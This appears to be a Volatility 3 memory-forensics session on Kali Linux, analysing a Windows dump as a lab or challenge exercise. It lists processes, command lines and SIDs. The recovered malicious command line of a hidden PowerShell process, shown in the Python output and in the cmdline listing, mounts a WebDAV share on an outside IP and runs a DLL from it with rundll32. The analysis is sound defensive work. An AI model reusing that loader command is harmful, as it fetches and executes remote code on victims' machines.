2216    628     wlms.exe        0xc90c08167240  2       -       0       False   2024-07-04 10:44:52.000000      N/A     Disabled
2272    628     MsMpEng.exe     0xc90c08168080  9       -       0       False   2024-07-04 10:44:52.000000      N/A     Disabled
2232    628     vm3dservice.ex  0xc90c08169240  3       -       0       False   2024-07-04 10:44:52.000000      N/A     Disabled
2080    628     svchost.exe     0xc90c0821f080  13      -       0       False   2024-07-04 10:44:52.000000      N/A     Disabled
6268    628     SecurityHealth  0xc90c082ab080  9       -       0       False   2024-07-04 10:45:15.000000      N/A     Disabled
2388    2232    vm3dservice.ex  0xc90c0838a200  4       -       1       False   2024-07-04 10:44:52.000000      N/A     Disabled
8280    764     SkypeBackgroun  0xc90c083af080  4       -       1       False   2024-07-15 04:06:48.000000      N/A     Disabled
2828    764     WmiPrvSE.exe    0xc90c0850e080  12      -       0       False   2024-07-04 10:44:53.000000      N/A     Disabled
2856    628     msdtc.exe       0xc90c08527280  9       -       0       False   2024-07-04 10:44:53.000000      N/A     Disabled
2736    628     dllhost.exe     0xc90c08548280  11      -       0       False   2024-07-04 10:44:53.000000      N/A     Disabled
2956    628     svchost.exe     0xc90c08637240  26      -       0       False   2024-07-04 10:44:53.000000      N/A     Disabled
4164    9296    SearchProtocol  0xc90c0863a080  4       -       1       False   2024-07-15 04:17:20.000000      N/A     Disabled
3216    440     sihost.exe      0xc90c087450c0  11      -       1       False   2024-07-04 10:44:59.000000      N/A     Disabled
3252    628     svchost.exe     0xc90c08759300  14      -       1       False   2024-07-04 10:44:59.000000      N/A     Disabled
3316    440     taskhostw.exe   0xc90c087d4300  9       -       1       False   2024-07-04 10:44:59.000000      N/A     Disabled
3504    1040    ctfmon.exe      0xc90c08838240  10      -       1       False   2024-07-04 10:44:59.000000      N/A     Disabled
3656    3616    explorer.exe    0xc90c088d1340  111     -       1       False   2024-07-04 10:44:59.000000      N/A     Disabled
3616    588     userinit.exe    0xc90c088d2340  0       -       1       False   2024-07-04 10:44:59.000000      2024-07-04 10:45:23.000000      Disabled
3148    628     svchost.exe     0xc90c08aad080  11      -       1       False   2024-07-04 10:45:01.000000      N/A     Disabled
4356    764     StartMenuExper  0xc90c08c8e080  13      -       1       False   2024-07-04 10:45:02.000000      N/A     Disabled
4500    764     RuntimeBroker.  0xc90c08e39340  3       -       1       False   2024-07-04 10:45:02.000000      N/A     Disabled
7792    628     svchost.exe     0xc90c08ee8080  3       -       0       False   2024-07-04 10:46:35.000000      N/A     Disabled
5768    5488    msedge.exe      0xc90c08eed080  16      -       1       False   2024-07-04 10:45:14.000000      N/A     Disabled
2416    3692    net.exe 0xc90c08fd6080  5       -       1       False   2024-07-15 07:00:06.000000      N/A     Disabled
4696    764     SearchApp.exe   0xc90c0900b080  52      -       1       False   2024-07-04 10:45:03.000000      N/A     Disabled
7848    764     RuntimeBroker.  0xc90c09090080  3       -       1       False   2024-07-04 10:46:21.000000      N/A     Disabled
4796    764     RuntimeBroker.  0xc90c091372c0  12      -       1       False   2024-07-04 10:45:03.000000      N/A     Disabled
5180    764     RuntimeBroker.  0xc90c092cb080  6       -       1       False   2024-07-04 10:45:09.000000      N/A     Disabled
832     628     svchost.exe     0xc90c092e2080  7       -       1       False   2024-07-15 07:00:06.000000      N/A     Disabled
5780    5488    msedge.exe      0xc90c092ec080  18      -       1       False   2024-07-04 10:45:14.000000      N/A     Disabled
5364    3656    thunderbird.ex  0xc90c09307080  50      -       1       False   2024-07-15 04:03:59.000000      N/A     Disabled
8544    764     dllhost.exe     0xc90c093130c0  5       -       0       False   2024-07-15 04:06:51.000000      N/A     Disabled
5488    3656    msedge.exe      0xc90c09380080  59      -       1       False   2024-07-04 10:45:13.000000      N/A     Disabled
6368    3656    vmtoolsd.exe    0xc90c093a7080  10      -       1       False   2024-07-04 10:45:15.000000      N/A     Disabled
6760    628     svchost.exe     0xc90c09408080  8       -       0       False   2024-07-04 10:46:54.000000      N/A     Disabled
7336    764     RuntimeBroker.  0xc90c09578080  5       -       1       False   2024-07-04 10:46:48.000000      N/A     Disabled
3004    5364    thunderbird.ex  0xc90c095ab080  4       -       1       False   2024-07-15 04:09:02.000000      N/A     Disabled
4492    5364    thunderbird.ex  0xc90c095ad080  16      -       1       False   2024-07-15 04:04:00.000000      N/A     Disabled
7540    5488    msedge.exe      0xc90c095da080  18      -       1       False   2024-07-04 10:45:35.000000      N/A     Disabled
5540    5488    msedge.exe      0xc90c096020c0  8       -       1       False   2024-07-04 10:45:13.000000      N/A     Disabled
7176    764     SkypeApp.exe    0xc90c09614080  55      -       1       False   2024-07-04 10:45:57.000000      N/A     Disabled
1880    5488    msedge.exe      0xc90c0963a080  17      -       1       False   2024-07-15 04:19:01.000000      N/A     Disabled
4464    5488    msedge.exe      0xc90c0963b080  17      -       1       False   2024-07-15 04:17:28.000000      N/A     Disabled
6016    628     svchost.exe     0xc90c0967d080  9       -       0       False   2024-07-04 10:46:52.000000      N/A     Disabled
6780    764     WWAHost.exe     0xc90c0968a340  31      -       1       False   2024-07-04 10:46:50.000000      N/A     Disabled
1728    6192    MicrosoftEdgeU  0xc90c09722080  4       -       0       True    2024-07-15 04:03:38.000000      N/A     Disabled
1608    440     taskhostw.exe   0xc90c09762080  5       -       1       False   2024-07-15 04:13:50.000000      N/A     Disabled
2820    764     smartscreen.ex  0xc90c09850080  13      -       1       False   2024-07-15 06:59:57.000000      N/A     Disabled
5760    628     svchost.exe     0xc90c0986a2c0  7       -       0       False   2024-07-04 10:45:13.000000      N/A     Disabled
5848    3656    SecurityHealth  0xc90c09880080  3       -       1       False   2024-07-04 10:45:15.000000      N/A     Disabled
5088    5488    msedge.exe      0xc90c098c9080  11      -       1       False   2024-07-04 10:46:14.000000      N/A     Disabled
8720    3656    notepad.exe     0xc90c098d2080  1       -       1       False   2024-07-15 04:08:10.000000      N/A     Disabled
6388    9296    SearchProtocol  0xc90c098dc080  7       -       0       False   2024-07-15 06:58:52.000000      N/A     Disabled
5792    5488    msedge.exe      0xc90c09916080  10      -       1       False   2024-07-04 10:45:14.000000      N/A     Disabled
9112    4120    wordpad.exe     0xc90c0991d080  8       -       1       False   2024-07-15 07:00:03.000000      N/A     Disabled
7160    764     SearchApp.exe   0xc90c09922080  30      -       1       False   2024-07-15 04:06:33.000000      N/A     Disabled
6604    764     TextInputHost.  0xc90c09950340  10      -       1       False   2024-07-04 10:45:16.000000      N/A     Disabled
9340    628     svchost.exe     0xc90c09ad4080  3       -       0       False   2024-07-15 04:14:05.000000      N/A     Disabled
8864    9296    SearchFilterHo  0xc90c0a077080  5       -       0       False   2024-07-15 06:59:00.000000      N/A     Disabled
6892    3692    conhost.exe     0xc90c0a09b0c0  5       -       1       False   2024-07-15 07:00:03.000000      N/A     Disabled
7692    628     SgrmBroker.exe  0xc90c0a1c5240  7       -       0       False   2024-07-04 10:46:53.000000      N/A     Disabled
4780    764     RuntimeBroker.  0xc90c0a1ee0c0  3       -       1       False   2024-07-15 04:02:32.000000      N/A     Disabled
6212    764     dllhost.exe     0xc90c0a5e4080  7       -       1       False   2024-07-04 10:46:52.000000      N/A     Disabled
6568    764     Calculator.exe  0xc90c0c2a3080  21      -       1       False   2024-07-15 04:09:51.000000      N/A     Disabled
8600    5364    thunderbird.ex  0xc90c0c41b080  15      -       1       False   2024-07-15 04:04:03.000000      N/A     Disabled
1400    764     RuntimeBroker.  0xc90c0c717080  4       -       1       False   2024-07-15 04:09:52.000000      N/A     Disabled
3644    5364    thunderbird.ex  0xc90c0c750080  4       -       1       False   2024-07-15 04:09:02.000000      N/A     Disabled
1920    5488    msedge.exe      0xc90c0c863080  16      -       1       False   2024-07-15 06:58:45.000000      N/A     Disabled
8332    5364    thunderbird.ex  0xc90c0c86d080  16      -       1       False   2024-07-15 04:04:12.000000      N/A     Disabled
10108   7460    AppVShNotify.e  0xc90c0c8d7080  3       -       1       False   2024-07-15 04:14:55.000000      N/A     Disabled
7460    628     OfficeClickToR  0xc90c0c8ea080  19      -       0       False   2024-07-15 04:06:45.000000      N/A     Disabled
10136   5488    msedge.exe      0xc90c0c9b9080  10      -       1       False   2024-07-15 04:18:53.000000      N/A     Disabled
6404    5488    msedge.exe      0xc90c0cbbd300  15      -       1       False   2024-07-15 06:58:52.000000      N/A     Disabled
                                                                                                                                                                                                                                           
┌──(kali㉿kali)-[~/Downloads]
└─$ vol -f 192-Reveal.dmp windows.memmap --dump --pid 3692   
Volatility 3 Framework 2.4.0
Progress:  100.00               PDB scanning finished                                
Virtual Physical        Size    Offset in File  File output

0x7ffe0000      0xc31000        0x1000  0x0     pid.3692.dmp
...
0xfc8cf95fe000  0x167e9000      0x1000  0x22bca000      pid.3692.dmp

┌──(kali㉿kali)-[~/Downloads]
└─$ strings -9 pid.3692.dmp | grep -P '\$(encodedCommand|command|bytes)'
edCommand.GetBytes($command)
    $encodedCommand = [Convert]::ToBase64String($bytes)
    $command = 'dir "c:\program files" '
    $bytes = [System.Text.Encoding]::Unicode.GetBytes($command)
    $encodedCommand = [Convert]::ToBase64String($bytes)
    powershell.exe -encodedCommand $encodedCommand
                                                                                                                                                                                                                                            
┌──(kali㉿kali)-[~/Downloads]
└─$ python               
Python 3.11.9 (main, Apr 10 2024, 13:16:36) [GCC 13.2.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> with open('pid.3692.dmp', 'rb') as file:
...     data = file.read()
... 
>>> len(data)
582791168
>>> data.find(b'whoami')
-1
>>> data.find(b'net ')
6477860
>>> data[6477860:6477900]
b'net use \\\\45.9.74.32@8888\\davwwwroot\\ ; '
>>> data[6477824:6477952]
b'powershell.exe  -windowstyle hidden net use \\\\45.9.74.32@8888\\davwwwroot\\ ; rundll32 \\\\45.9.74.32@8888\\davwwwroot\\3435.dll,entry'
>>> exit()

┌──(kali㉿kali)-[~/Downloads]
└─$ vol -f 192-Reveal.dmp windows.cmdline                            
Volatility 3 Framework 2.4.0
Progress:  100.00               PDB scanning finished                                
PID     Process Args

4       System  Required memory at 0x20 is inaccessible (swapped)
92      Registry        Required memory at 0x20 is not valid (process exited?)
300     smss.exe        Process 300: Required memory at 0x8141d08000 is not valid (incomplete layer memory_layer?)
416     csrss.exe       %SystemRoot%\system32\csrss.exe ObjectDirectory=\Windows SharedSection=1024,20480,768 Windows=On SubSystemType=Windows ServerDll=basesrv,1 ServerDll=winsrv:UserServerDllInitialization,3 ServerDll=sxssrv,4 ProfileControl=Off MaxRequestThreads=16
492     wininit.exe     Required memory at 0x8dd111f020 is inaccessible (swapped)
512     csrss.exe       %SystemRoot%\system32\csrss.exe ObjectDirectory=\Windows SharedSection=1024,20480,768 Windows=On SubSystemType=Windows ServerDll=basesrv,1 ServerDll=winsrv:UserServerDllInitialization,3 ServerDll=sxssrv,4 ProfileControl=Off MaxRequestThreads=16
588     winlogon.exe    winlogon.exe
628     services.exe    C:\Windows\system32\services.exe
636     lsass.exe       C:\Windows\system32\lsass.exe
748     fontdrvhost.ex  Required memory at 0x1ef2831020 is not valid (process exited?)
752     fontdrvhost.ex  Required memory at 0x22512c41a28 is inaccessible (swapped)
764     svchost.exe     C:\Windows\system32\svchost.exe -k DcomLaunch -p
872     svchost.exe     C:\Windows\system32\svchost.exe -k RPCSS -p
956     dwm.exe "dwm.exe"
440     svchost.exe     C:\Windows\system32\svchost.exe -k netsvcs -p
420     svchost.exe     C:\Windows\system32\svchost.exe -k LocalServiceNoNetwork -p
656     svchost.exe     C:\Windows\System32\svchost.exe -k LocalServiceNetworkRestricted -p
1040    svchost.exe     C:\Windows\System32\svchost.exe -k LocalSystemNetworkRestricted -p
1112    svchost.exe     C:\Windows\system32\svchost.exe -k LocalService -p
1260    svchost.exe     C:\Windows\System32\svchost.exe -k NetworkService -p
1452    MemCompression  Required memory at 0x20 is not valid (process exited?)
1520    svchost.exe     C:\Windows\System32\svchost.exe -k LocalServiceNetworkRestricted -p
1680    svchost.exe     C:\Windows\system32\svchost.exe -k appmodel -p
1688    svchost.exe     Required memory at 0xb59a32b020 is inaccessible (swapped)
1696    svchost.exe     Required memory at 0x71e9c1e020 is inaccessible (swapped)
1864    spoolsv.exe     C:\Windows\System32\spoolsv.exe
1944    svchost.exe     C:\Windows\system32\svchost.exe -k LocalServiceNoNetworkFirewall -p
1952    svchost.exe     Required memory at 0xad7a360020 is inaccessible (swapped)
2080    svchost.exe     C:\Windows\System32\svchost.exe -k utcsvc -p
2216    wlms.exe        Process 2216: Required memory at 0x184900b10000 is not valid (incomplete layer memory_layer?)
2232    vm3dservice.ex  Required memory at 0x152614c1ae8 is inaccessible (swapped)
2248    vmtoolsd.exe    Required memory at 0x18f2c40211c is inaccessible (swapped)
2256    VGAuthService.  Process 2256: Required memory at 0x14848c80000 is not valid (incomplete layer memory_layer?)
2272    MsMpEng.exe     "C:\Program Files\Windows Defender\MsMpEng.exe"
2388    vm3dservice.ex  Required memory at 0x1e874be1ae8 is inaccessible (swapped)
2736    dllhost.exe     Required memory at 0xaf422cd020 is inaccessible (swapped)
2828    WmiPrvSE.exe    Required memory at 0x1f77fba2104 is inaccessible (swapped)
2856    msdtc.exe       Process 2856: Required memory at 0x8104a8b4000 is not valid (incomplete layer memory_layer?)
2956    svchost.exe     Required memory at 0xdb21702020 is inaccessible (swapped)
3216    sihost.exe      sihost.exe
3252    svchost.exe     C:\Windows\system32\svchost.exe -k UnistackSvcGroup
3316    taskhostw.exe   taskhostw.exe {222A245B-E637-4AE9-A93F-A59CA119A75E}
3504    ctfmon.exe      "ctfmon.exe"
3616    userinit.exe    Required memory at 0xca66d46020 is not valid (process exited?)
3656    explorer.exe    C:\Windows\Explorer.EXE
3148    svchost.exe     C:\Windows\system32\svchost.exe -k ClipboardSvcGroup -p
4356    StartMenuExper  "C:\Windows\SystemApps\Microsoft.Windows.StartMenuExperienceHost_cw5n1h2txyewy\StartMenuExperienceHost.exe" -ServerName:App.AppXywbrabmsek0gm3tkwpr5kwzbs55tkqay.mca
4500    RuntimeBroker.  Required memory at 0xa02e95020 is inaccessible (swapped)
4696    SearchApp.exe
4796    RuntimeBroker.  C:\Windows\System32\RuntimeBroker.exe -Embedding
5180    RuntimeBroker.  Required memory at 0x20582803378 is inaccessible (swapped)
5488    msedge.exe      "C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" 
5540    msedge.exe      Required memory at 0xdb132ba020 is inaccessible (swapped)
5760    svchost.exe     Required memory at 0x70eb844020 is inaccessible (swapped)
5768    msedge.exe      Required memory at 0x19ac9a04000 is inaccessible (swapped)
5780    msedge.exe      "C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --type=utility --utility-sub-type=network.mojom.NetworkService --lang=en-US --service-sandbox-type=none --field-trial-handle=1928,i,4550380774351628999,14075719362826743519,262144 --variations-seed-version --mojo-platform-channel-handle=2684 /prefetch:3
5792    msedge.exe      Required memory at 0x22837c039b8 is inaccessible (swapped)
5848    SecurityHealth  "C:\Windows\System32\SecurityHealthSystray.exe" 
6268    SecurityHealth  C:\Windows\system32\SecurityHealthService.exe
6368    vmtoolsd.exe    "C:\Program Files\VMware\VMware Tools\vmtoolsd.exe" -n vmusr
6604    TextInputHost.  "C:\Windows\SystemApps\MicrosoftWindows.Client.CBS_cw5n1h2txyewy\TextInputHost.exe" -ServerName:InputApp.AppXjd5de1g66v206tj52m9d0dtpppx4cgpn.mca
7540    msedge.exe      Required memory at 0x6aac0cc020 is inaccessible (swapped)
7176    SkypeApp.exe    Required memory at 0xbc52ca8020 is inaccessible (swapped)
5088    msedge.exe      "C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --type=utility --utility-sub-type=edge_search_indexer.mojom.SearchIndexerInterfaceBroker --lang=en-US --service-sandbox-type=search_indexer --message-loop-type-ui --field-trial-handle=7556,i,4550380774351628999,14075719362826743519,262144 --variations-seed-version --mojo-platform-channel-handle=7548 /prefetch:8
7848    RuntimeBroker.  Required memory at 0x7fff036020 is inaccessible (swapped)
7792    svchost.exe     C:\Windows\system32\svchost.exe -k LocalService -p
7336    RuntimeBroker.  Required memory at 0x2b16af4020 is inaccessible (swapped)
6780    WWAHost.exe     Required memory at 0x62df818020 is inaccessible (swapped)
6700    ApplicationFra  C:\Windows\system32\ApplicationFrameHost.exe -Embedding
6016    svchost.exe     Required memory at 0x2b36ba03388 is inaccessible (swapped)
6212    dllhost.exe     Required memory at 0xbd69c3e020 is inaccessible (swapped)
7692    SgrmBroker.exe  Required memory at 0x1c5a4cd10e8 is inaccessible (swapped)
6760    svchost.exe     C:\Windows\System32\svchost.exe -k LocalServiceNetworkRestricted -p
4296    ShellExperienc  Required memory at 0x4ee0719020 is inaccessible (swapped)
4780    RuntimeBroker.  Required memory at 0xfa9c0d7020 is inaccessible (swapped)
1200    msedge.exe      Required memory at 0xe897ce3020 is inaccessible (swapped)
1728    MicrosoftEdgeU  Required memory at 0x991b38 is inaccessible (swapped)
5364    thunderbird.ex  "C:\Program Files\Mozilla Thunderbird\thunderbird.exe" 
4492    thunderbird.ex  Required memory at 0x2e2c3b3020 is inaccessible (swapped)
8600    thunderbird.ex  Required memory at 0x6891198020 is inaccessible (swapped)
8332    thunderbird.ex  Required memory at 0x787e200020 is inaccessible (swapped)
7160    SearchApp.exe   Required memory at 0xc6a0185020 is inaccessible (swapped)
7460    OfficeClickToR  Required memory at 0x167c8972156 is inaccessible (swapped)
8280    SkypeBackgroun  Required memory at 0x3cd1d6020 is inaccessible (swapped)
8544    dllhost.exe     Required memory at 0xa6bbb17020 is inaccessible (swapped)
8720    notepad.exe     "C:\Windows\system32\notepad.exe" 
3644    thunderbird.ex  Required memory at 0xd8b9e2a020 is inaccessible (swapped)
3004    thunderbird.ex  Required memory at 0x9364c2020 is inaccessible (swapped)
6568    Calculator.exe  Required memory at 0x7bf0845020 is inaccessible (swapped)
1400    RuntimeBroker.  Required memory at 0x986593c020 is inaccessible (swapped)
1608    taskhostw.exe   taskhostw.exe
9340    svchost.exe     C:\Windows\system32\svchost.exe -k WbioSvcGroup
10108   AppVShNotify.e  Required memory at 0x1b2d39f1b08 is inaccessible (swapped)
9296    SearchIndexer.  C:\Windows\system32\SearchIndexer.exe /Embedding
4164    SearchProtocol  "C:\Windows\system32\SearchProtocolHost.exe" Global\UsGthrFltPipeMssGthrPipe_S-1-5-21-3274565340-3808842250-3617890653-10012_ Global\UsGthrCtrlFltPipeMssGthrPipe_S-1-5-21-3274565340-3808842250-3617890653-10012 1 -2147483646 "Software\Microsoft\Windows Search" "Mozilla/4.0 (compatible; MSIE 6.0; Windows NT; MS Search 4.0 Robot)" "C:\ProgramData\Microsoft\Search\Data\Temp\usgthrsvc" "DownLevelDaemon"  "1"
4464    msedge.exe      "C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --type=renderer --disable-gpu-compositing --lang=en-US --js-flags=--ms-user-locale= --device-scale-factor=1 --num-raster-threads=1 --renderer-client-id=145 --time-ticks-at-unix-epoch=-1720089883345586 --launch-time-ticks=1128944393 --field-trial-handle=10996,i,4550380774351628999,14075719362826743519,262144 --variations-seed-version --mojo-platform-channel-handle=9344 /prefetch:1
10136   msedge.exe      Required memory at 0xd833767020 is inaccessible (swapped)
1880    msedge.exe      "C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --type=renderer --disable-gpu-compositing --lang=en-US --js-flags=--ms-user-locale= --device-scale-factor=1 --num-raster-threads=1 --renderer-client-id=153 --time-ticks-at-unix-epoch=-1720089883345586 --launch-time-ticks=1222488836 --field-trial-handle=10948,i,4550380774351628999,14075719362826743519,262144 --variations-seed-version --mojo-platform-channel-handle=7820 /prefetch:1
7428    audiodg.exe     C:\Windows\system32\AUDIODG.EXE 0x4f0
1920    msedge.exe      Required memory at 0x2353d002cd8 is inaccessible (swapped)
6388    SearchProtocol  "C:\Windows\system32\SearchProtocolHost.exe" Global\UsGthrFltPipeMssGthrPipe3_ Global\UsGthrCtrlFltPipeMssGthrPipe3 1 -2147483646 "Software\Microsoft\Windows Search" "Mozilla/4.0 (compatible; MSIE 6.0; Windows NT; MS Search 4.0 Robot)" "C:\ProgramData\Microsoft\Search\Data\Temp\usgthrsvc" "DownLevelDaemon" 
6404    msedge.exe      Required memory at 0x9608fea020 is inaccessible (swapped)
8864    SearchFilterHo  "C:\Windows\system32\SearchFilterHost.exe" 0 804 808 816 8192 812 788 
2820    smartscreen.ex  C:\Windows\System32\smartscreen.exe -Embedding
9112    wordpad.exe     "C:\Program Files\Windows NT\Accessories\wordpad.exe" 
3692    powershell.exe  powershell.exe  -windowstyle hidden net use \\45.9.74.32@8888\davwwwroot\ ; rundll32 \\45.9.74.32@8888\davwwwroot\3435.dll,entry
6892    conhost.exe     \??\C:\Windows\system32\conhost.exe 0x4
2416    net.exe "C:\Windows\system32\net.exe" use \\45.9.74.32@8888\davwwwroot\
832     svchost.exe     C:\Windows\system32\svchost.exe -k PrintWorkflow
                                                                                                                                                                                                                                            
┌──(kali㉿kali)-[~/Downloads]
└─$ vol -f 192-Reveal.dmp windows.getsids.GetSIDs
Volatility 3 Framework 2.4.0
Progress:  100.00               PDB scanning finished                                
PID     Process SID     Name

4       System  S-1-5-18        Local System
4       System  S-1-5-32-544    Administrators
4       System  S-1-1-0 Everyone
4       System  S-1-5-11        Authenticated Users
4       System  S-1-16-16384    System Mandatory Level
92      Registry        S-1-5-18        Local System
92      Registry        S-1-5-32-544    Administrators
92      Registry        S-1-1-0 Everyone
92      Registry        S-1-5-11        Authenticated Users
92      Registry        S-1-16-16384    System Mandatory Level
300     smss.exe        S-1-5-18        Local System
300     smss.exe        S-1-5-32-544    Administrators
300     smss.exe        S-1-1-0 Everyone
300     smss.exe        S-1-5-11        Authenticated Users
300     smss.exe        S-1-16-16384    System Mandatory Level
416     csrss.exe       S-1-5-18        Local System
416     csrss.exe       S-1-5-32-544    Administrators
416     csrss.exe       S-1-1-0 Everyone
416     csrss.exe       S-1-5-11        Authenticated Users
416     csrss.exe       S-1-16-16384    System Mandatory Level
492     wininit.exe     S-1-5-18        Local System
492     wininit.exe     S-1-5-32-544    Administrators
492     wininit.exe     S-1-1-0 Everyone
492     wininit.exe     S-1-5-11        Authenticated Users
492     wininit.exe     S-1-16-16384    System Mandatory Level
512     csrss.exe       S-1-5-18        Local System
512     csrss.exe       S-1-5-32-544    Administrators
512     csrss.exe       S-1-1-0 Everyone
512     csrss.exe       S-1-5-11        Authenticated Users
512     csrss.exe       S-1-16-16384    System Mandatory Level
588     winlogon.exe    S-1-5-18        Local System
588     winlogon.exe    S-1-5-32-544    Administrators
588     winlogon.exe    S-1-1-0 Everyone
588     winlogon.exe    S-1-5-11        Authenticated Users
588     winlogon.exe    S-1-16-16384    System Mandatory Level
628     services.exe    S-1-5-18        Local System
628     services.exe    S-1-5-32-544    Administrators
628     services.exe    S-1-1-0 Everyone
628     services.exe    S-1-5-11        Authenticated Users
628     services.exe    S-1-16-16384    System Mandatory Level
636     lsass.exe       S-1-5-18        Local System
636     lsass.exe       S-1-5-32-544    Administrators
636     lsass.exe       S-1-1-0 Everyone
636     lsass.exe       S-1-5-11        Authenticated Users
636     lsass.exe       S-1-16-16384    System Mandatory Level
748     fontdrvhost.ex  S-1-5-96-0-0    -
748     fontdrvhost.ex  S-1-16-4096     Low Mandatory Level
748     fontdrvhost.ex  S-1-1-0 Everyone
748     fontdrvhost.ex  S-1-5-32-545    Users
748     fontdrvhost.ex  S-1-5-4 Interactive
748     fontdrvhost.ex  S-1-5-11        Authenticated Users
748     fontdrvhost.ex  S-1-5-15        This Organization
748     fontdrvhost.ex  S-1-5-5-0-49402 Logon Session
748     fontdrvhost.ex  S-1-5-96-0      -
752     fontdrvhost.ex  S-1-5-96-0-1    -
752     fontdrvhost.ex  S-1-16-4096     Low Mandatory Level
752     fontdrvhost.ex  S-1-1-0 Everyone
752     fontdrvhost.ex  S-1-5-32-545    Users
752     fontdrvhost.ex  S-1-5-4 Interactive
752     fontdrvhost.ex  S-1-2-1 Console Logon (Users who are logged onto the physical console)
752     fontdrvhost.ex  S-1-5-11        Authenticated Users
752     fontdrvhost.ex  S-1-5-15        This Organization
752     fontdrvhost.ex  S-1-5-5-0-49411 Logon Session
752     fontdrvhost.ex  S-1-5-96-0      -
764     svchost.exe     S-1-5-18        Local System
764     svchost.exe     S-1-16-16384    System Mandatory Level
764     svchost.exe     S-1-1-0 Everyone
764     svchost.exe     S-1-5-32-545    Users
764     svchost.exe     S-1-5-6 Service
764     svchost.exe     S-1-5-11        Authenticated Users
764     svchost.exe     S-1-5-15        This Organization
764     svchost.exe     S-1-5-80-1988685059-1921232356-378231328-2704142597-890457928   -
764     svchost.exe     S-1-5-80-1601830629-990752416-3372939810-977361409-3075122917   DcomLaunch
764     svchost.exe     S-1-5-80-2659457741-469498900-3203170401-3149177360-3048467625  -
764     svchost.exe     S-1-5-80-1230977110-1477712667-2747199032-477530733-939374687   -
764     svchost.exe     S-1-5-80-1981970923-922788642-3535304421-2999920573-318732269   PlugPlay
764     svchost.exe     S-1-5-80-2343416411-2961288913-598565901-392633850-2111459193   Power
764     svchost.exe     S-1-5-80-1662832393-3268938575-4001313665-1200257238-783911988  -
764     svchost.exe     S-1-5-5-0-49702 Logon Session
764     svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
764     svchost.exe     S-1-5-32-544    Administrators
872     svchost.exe     S-1-5-20        NT Authority
872     svchost.exe     S-1-16-16384    System Mandatory Level
872     svchost.exe     S-1-1-0 Everyone
872     svchost.exe     S-1-5-32-545    Users
872     svchost.exe     S-1-5-6 Service
872     svchost.exe     S-1-5-11        Authenticated Users
872     svchost.exe     S-1-5-15        This Organization
872     svchost.exe     S-1-5-80-521322694-906040134-3864710659-1525148216-3451224162   RpcEptMapper
872     svchost.exe     S-1-5-80-979556362-403687129-3954533659-2335141334-1547273080   RpcSs
872     svchost.exe     S-1-5-5-0-64294 Logon Session
872     svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
956     dwm.exe S-1-5-90-0-1    -
956     dwm.exe S-1-16-16384    System Mandatory Level
956     dwm.exe S-1-1-0 Everyone
956     dwm.exe S-1-5-32-545    Users
956     dwm.exe S-1-5-4 Interactive
956     dwm.exe S-1-2-1 Console Logon (Users who are logged onto the physical console)
956     dwm.exe S-1-5-11        Authenticated Users
956     dwm.exe S-1-5-15        This Organization
956     dwm.exe S-1-5-19        NT Authority
956     dwm.exe S-1-2-0 Local (Users with the ability to log in locally)
956     dwm.exe S-1-5-90-0      -
440     svchost.exe     S-1-5-18        Local System
440     svchost.exe     S-1-16-16384    System Mandatory Level
440     svchost.exe     S-1-1-0 Everyone
440     svchost.exe     S-1-5-32-545    Users
440     svchost.exe     S-1-5-6 Service
440     svchost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
440     svchost.exe     S-1-5-11        Authenticated Users
440     svchost.exe     S-1-5-15        This Organization
440     svchost.exe     S-1-5-80-2962817144-200689703-2266453665-3849882635-1986547430  BDESVC
440     svchost.exe     S-1-5-80-864916184-135290571-3087830041-1716922880-4237303741   BITS
440     svchost.exe     S-1-5-80-3841379657-834162867-3056945855-2577476187-70241904    -
440     svchost.exe     S-1-5-80-286057374-2594772386-1471686342-3682429118-820474675   -
440     svchost.exe     S-1-5-80-3578261754-285310837-913589462-2834155770-667502746    EapHost
440     svchost.exe     S-1-5-80-698886940-375981264-2691324669-2937073286-3841916615   IKEEXT
440     svchost.exe     S-1-5-80-62724632-2456781206-3863850748-1496050881-1042387526   iphlpsvc
440     svchost.exe     S-1-5-80-879696042-2351668846-370232824-2524288904-4023536711   LanmanServer
440     svchost.exe     S-1-5-80-3704025948-1094794811-1175534343-2088422159-783153058  -
440     svchost.exe     S-1-5-80-917953661-2020045820-2727011118-2260243830-4032185929  MSiSCSI
440     svchost.exe     S-1-5-80-3719317199-3405270365-2794832041-2304024896-2914089004 -
440     svchost.exe     S-1-5-80-154974075-1852685594-3179713959-2755908004-3936262621  -
440     svchost.exe     S-1-5-80-3290392786-819420393-1694314755-3737624005-3552167228  -
440     svchost.exe     S-1-5-80-2949785411-1458004381-4011503523-1439849274-3428788682 -
440     svchost.exe     S-1-5-80-1802467488-1541022566-2033325545-854566965-652742428   RasAuto
440     svchost.exe     S-1-5-80-4125092361-1567024937-842823819-2091237918-836075745   Schedule
440     svchost.exe     S-1-5-80-4259241309-1822918763-1176128033-1339750638-3428293995 SENS
440     svchost.exe     S-1-5-80-4022436659-1090538466-1613889075-870485073-3428993833  SessionEnv
440     svchost.exe     S-1-5-80-2009329905-444645132-2728249442-922493431-93864177     SharedAccess
440     svchost.exe     S-1-5-80-1690854464-3758363787-3981977099-3843555589-1401248062 ShellHWDetection
440     svchost.exe     S-1-5-80-1139522462-2689595747-457373284-4037083511-4201549542  -
440     svchost.exe     S-1-5-80-223807737-1693445485-119162242-1977420160-1403034029   -
440     svchost.exe     S-1-5-80-3594706986-2537596223-181334840-1741483385-1351671666  wercplsupport
440     svchost.exe     S-1-5-80-3750560858-172214265-3889451188-1914796615-4100997547  Winmgmt
440     svchost.exe     S-1-5-80-2429767553-128593128-2427591838-1778256749-2155598187  -
440     svchost.exe     S-1-5-80-2952724807-2252311773-3412998076-2712868122-780978283  -
440     svchost.exe     S-1-5-80-3577588319-513283748-931039988-2701962192-2148388740   -
440     svchost.exe     S-1-5-80-1938892561-4120931771-3580170924-3403102300-2651602529 -
440     svchost.exe     S-1-5-80-1014140700-3308905587-3330345912-272242898-93311788    wuauserv
440     svchost.exe     S-1-5-80-1352715831-1104254428-97934242-2131353953-1898040052   -
440     svchost.exe     S-1-5-5-0-75769 Logon Session
440     svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
440     svchost.exe     S-1-5-32-544    Administrators
420     svchost.exe     S-1-5-19        NT Authority
